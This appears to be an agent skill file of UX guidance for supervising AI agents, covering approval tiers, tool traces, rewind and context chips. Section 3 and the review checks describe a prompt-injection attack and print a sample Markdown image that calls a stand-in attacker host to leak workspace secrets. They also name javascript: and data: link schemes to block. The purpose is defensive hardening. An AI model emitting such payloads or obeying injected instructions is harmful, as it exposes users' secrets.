---
name: ai-ux-designer
version: 1.0.0
description: "Agentic AI product UX: supervision over chat, Ask/Plan/Agent/Debug modes, autonomy dial, risk-tiered HITL approvals, untrusted model-output rendering, live tool traces, streaming scroll, mid-stream steering, turn rewind, and context chips. Use when designing AI agent interfaces."
---

# Agentic AI Interface Craft

How to design user interfaces that supervise, steer and reverse AI agents safely inside real products. Complements [ui-ux-architect](../ui-ux-architect/SKILL.md) (accessibility/visual floor, plus `AGENTIC_DESIGN.md` for *designing with agents*) and [ide-ui-designer](../ide-ui-designer/SKILL.md) (editor shells and explorer badges).

## 1. Supervision over raw chat

Forcing users to express multi-step tasks through an empty text box adds cognitive load and hides system state. Treat chat as an orchestrator beside task-native views, not as the only surface.

- **Hybrid task UIs:** pair conversation with structured cards, tables, editors, previews and parameter controls so users act directly instead of typing prose commands.
- **Seamless layout switching:** offer an instant layout toggle (for example `Agent | Split | Focus`) that shifts between full-width conversation, side-by-side workspace, and distraction-free work without losing session state or scroll position.
- **Scaffold empty states:** replace bare prompts with concrete starters, capability cues and current-context indicators. Prefer prefill-not-send templates so users inspect before executing.
- **Post-turn next actions:** surface 2 to 3 contextual action chips above the composer after a turn finishes (run checks, review diff, apply fix, deploy preview) to eliminate guesswork.

## 2. Intent preview, interactive modes and the autonomy dial

Make how much freedom the agent has obvious before it acts.

- **Distinct interactive modes:** separate read-only exploration (**Ask**), propose-first planning (**Plan**), direct execution (**Agent / Build**), and fault diagnosis (**Debug / Verify**) with unmistakable labels and policy pills.
- **Plan disclosure before edits:** in propose-first mode, show a concrete manifest of files, records or steps to be created or modified, with checkboxes or toggles so the user can trim scope before approving.
- **Structured clarification gates:** when requirements are ambiguous, pause with a focused question card offering clickable quick-answer choices plus free-text override rather than guessing or dumping a long questionnaire.
- **Autonomy dial:** let users pick the approval level per session or task (ask on every write, auto-apply reversible workspace edits and gate external/destructive actions, or autonomous run inside a sandbox).

## 3. Risk-tiered human-in-the-loop (HITL) checkpoints

Binary approve/deny modals on every call create rubber-stamp fatigue. Match friction to blast radius.

| Risk tier | Examples | UX treatment |
|---|---|---|
| Low | Read files, search docs, inspect diagnostics | Proceed silently; summarize inside the collapsible trace |
| Medium | Draft workspace edits, refactor local files | Apply or stage as inline diffs with granular Accept / Revert |
| High | External writes, deploys, deletes, live state mutation | Hard approval gate with plain-language consequence and explicit confirm |

- **Show the exact payload:** display structured tables or diffs of what will change (target, current value, proposed value, affected scope).
- **Allow inline payload editing:** where safe, let users adjust proposed parameters or arguments right inside the approval card before confirming, instead of denying and re-prompting.
- **Treat model output as untrusted data:** escape tool arguments, generated text and diffs; never auto-execute embedded links or instructions from untrusted content. In rendered Markdown, disallow raw HTML, allowlist link URL schemes (`https:`, `mailto:`; block `javascript:` and `data:`), block or CSP-restrict external Markdown images (`img-src 'self'` or click-to-load proxy) so prompt-injected `![](https://attacker.example/leak?...)` cannot exfiltrate workspace secrets on render, and disable auto-unfurling of model-emitted URLs.

## 4. Live tool visibility, progressive disclosure and streaming scroll

Make execution observable without drowning the user in logs.

- **Structured tool steps:** show concise step rows (tool name, target, duration, status) rather than raw JSON blobs or opaque spinners.
- **Collapse completed runs:** group finished tool calls and reasoning traces behind a 1-line `<details>` summary (for example `5 workspace calls · 0 errors, 1 warning`) so answers stay scannable while full traces remain one click away.
- **Prominent Stop control:** keep a clear **Stop** button visible throughout active generation or tool execution.
- **Non-hijacking autoscroll:** follow streaming tokens only while the user is already anchored at the bottom. If the user scrolls upward to read earlier turns, stop auto-scrolling and show a floating `Jump to latest` indicator with unread count.
- **Adjacent citations:** place source links, file:line references or record IDs directly beside the claims they support.

## 5. Mid-stream steering and turn-level recovery

Users must be able to correct course early and undo mistakes cheaply.

- **Steer / queue mid-turn:** while an agent turn is running, keep the composer usable to queue a steering correction for the next tool boundary instead of forcing users to cancel and lose progress.
- **Turn-level checkpoints and Rewind:** record a snapshot boundary per turn and place a 1-click **Rewind** action directly on turn headers inside the conversation so users can roll back both edits and context without hunting through a separate history screen.
- **Granular revert:** offer both batch (**Accept all / Revert all**) and per-file or per-hunk controls whenever a turn mutates multiple artifacts.
- **Clear blocked states:** when an agent hits missing credentials, validation failures or repeated errors, switch to a visible blocked banner naming the cause and offering concrete recovery actions.

## 6. Context chips and explicit working memory

Users should never have to guess what the model can currently see.

- **Removable pinned chips:** render `@`-mentioned files, records and attachments as removable (`x`) chips in or above the composer.
- **Separate implicit from explicit context:** visually distinguish automatically attached context (active file, cursor line, selected runtime/environment) from items the user explicitly pinned.
- **Scope and budget cue:** on long sessions, display a compact context-usage or compaction indicator so users know when older turns are being summarized.
- **Explorer synchronization:** highlight files referenced, created, modified or actively written by the agent inside the file tree using the badge vocabulary in [ide-ui-designer §3](../ide-ui-designer/SKILL.md#3-explorer-trees-tabs-and-safety-signaling), with reduced-motion-safe status cues.

## 7. Review checks

Walk one multi-step agent flow in a real browser and verify each row:

| Check | How |
|---|---|
| Autoscroll never fights the reader | scroll up mid-stream; confirm viewport stays put and `Jump to latest` appears |
| Stop and Steer both work mid-turn | trigger a running turn; queue a steering note and verify Stop stays reachable |
| Completed tool runs collapse cleanly | expand and collapse `<details>` summary by mouse and keyboard |
| Approval card shows exact payload and edits cleanly | inspect diff/table, edit a proposed field inline, confirm denied/canceled state preserves work |
| Rewind restores cleanly from the conversation | trigger turn rewind and verify both artifacts and active context reset clearly |
| Context chips communicate scope | pin and remove `@` chips; confirm implicit context reads differently from pinned items |
| Untrusted content renders safely | feed markup, `javascript:`/`data:` links, and external `![](https://...)` images into tool outputs and approval arguments; confirm escaping, scheme blocking, no image fetch and no auto-unfurl |
